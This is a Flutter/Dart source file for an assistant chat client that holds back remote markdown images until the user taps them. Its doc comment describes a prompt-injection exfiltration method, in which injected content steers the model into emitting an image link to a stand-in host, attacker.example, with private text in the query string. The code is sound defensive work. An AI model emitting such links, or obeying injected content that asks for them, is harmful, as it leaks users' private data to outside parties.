import 'package:aura_client/core/design_system/design_system.dart';
import 'package:aura_client/l10n/l10n.dart';
import 'package:flutter/material.dart';
import 'package:flutter_markdown/flutter_markdown.dart';

/// Creates the provider that fetches a remote markdown image once the user has asked for it.
/// Replaced in tests so no real request is made.
@visibleForTesting
ImageProvider Function(Uri uri) remoteMarkdownImageProviderFactory = _networkImage;

ImageProvider _networkImage(Uri uri) => NetworkImage(uri.toString());

/// `sizedImageBuilder` for every [MarkdownBody] that shows assistant, tool or retrieved content.
///
/// A model answer can be steered by a document, e-mail, web page or tool result into emitting
/// `![](https://attacker.example/p?d=<private text>)`. flutter_markdown's default builder fetches that
/// URL the moment the message is laid out, which sends the private text to the attacker without any
/// click (audit W-05). So a remote (`http`/`https`) image is not requested until the person taps its
/// placeholder; `data:` images are decoded locally and need no request; anything else (relative paths,
/// `file:`, `resource:`) is never opened from model output and shows its alt text instead.
Widget gatedMarkdownImage(MarkdownImageConfig config) {
  final uri = config.uri;
  final alt = config.alt;
  if (uri.scheme == 'data') {
    final data = uri.data;
    if (data != null && data.mimeType.startsWith('image/')) {
      return Image.memory(
        data.contentAsBytes(),
        width: config.width,
        height: config.height,
        semanticLabel: alt,
        errorBuilder: (_, _, _) => _AltText(alt),
      );
    }
    return _AltText(alt);
  }
  if (uri.scheme == 'http' || uri.scheme == 'https') {
    return RemoteMarkdownImage(
      key: ValueKey('remote-markdown-image-${uri.host}'),
      uri: uri,
      alt: alt,
      width: config.width,
      height: config.height,
    );
  }
  return _AltText(alt);
}

/// A placeholder that loads [uri] only after a tap.
class RemoteMarkdownImage extends StatefulWidget {
  const RemoteMarkdownImage({super.key, required this.uri, this.alt, this.width, this.height});

  final Uri uri;
  final String? alt;
  final double? width;
  final double? height;

  @override
  State<RemoteMarkdownImage> createState() => _RemoteMarkdownImageState();
}

class _RemoteMarkdownImageState extends State<RemoteMarkdownImage> {
  bool _loaded = false;

  @override
  Widget build(BuildContext context) {
    if (_loaded) {
      return Image(
        image: remoteMarkdownImageProviderFactory(widget.uri),
        width: widget.width,
        height: widget.height,
        semanticLabel: widget.alt,
        errorBuilder: (context, _, _) => _AltText(widget.alt ?? context.l10n.markdownImageLoadFailed),
      );
    }
    final label = context.l10n.markdownImageTapToLoad(widget.uri.host);
    final scheme = Theme.of(context).colorScheme;
    return Semantics(
      button: true,
      label: label,
      excludeSemantics: true,
      child: InkWell(
        key: const ValueKey('remote-markdown-image-load'),
        borderRadius: BorderRadius.circular(AuraRadius.md),
        onTap: () => setState(() => _loaded = true),
        child: Container(
          padding: const EdgeInsets.symmetric(horizontal: AuraSpacing.md, vertical: AuraSpacing.sm),
          decoration: BoxDecoration(
            border: Border.all(color: scheme.outlineVariant),
            borderRadius: BorderRadius.circular(AuraRadius.md),
          ),
          child: Row(
            mainAxisSize: MainAxisSize.min,
            children: [
              Icon(Icons.image_outlined, size: 18, color: scheme.onSurfaceVariant),
              const SizedBox(width: AuraSpacing.sm),
              Flexible(child: Text(label, style: TextStyle(color: scheme.onSurfaceVariant))),
            ],
          ),
        ),
      ),
    );
  }
}

class _AltText extends StatelessWidget {
  const _AltText(this.alt);

  final String? alt;

  @override
  Widget build(BuildContext context) {
    final text = alt;
    if (text == null || text.isEmpty) return const SizedBox.shrink();
    return Text(text);
  }
}
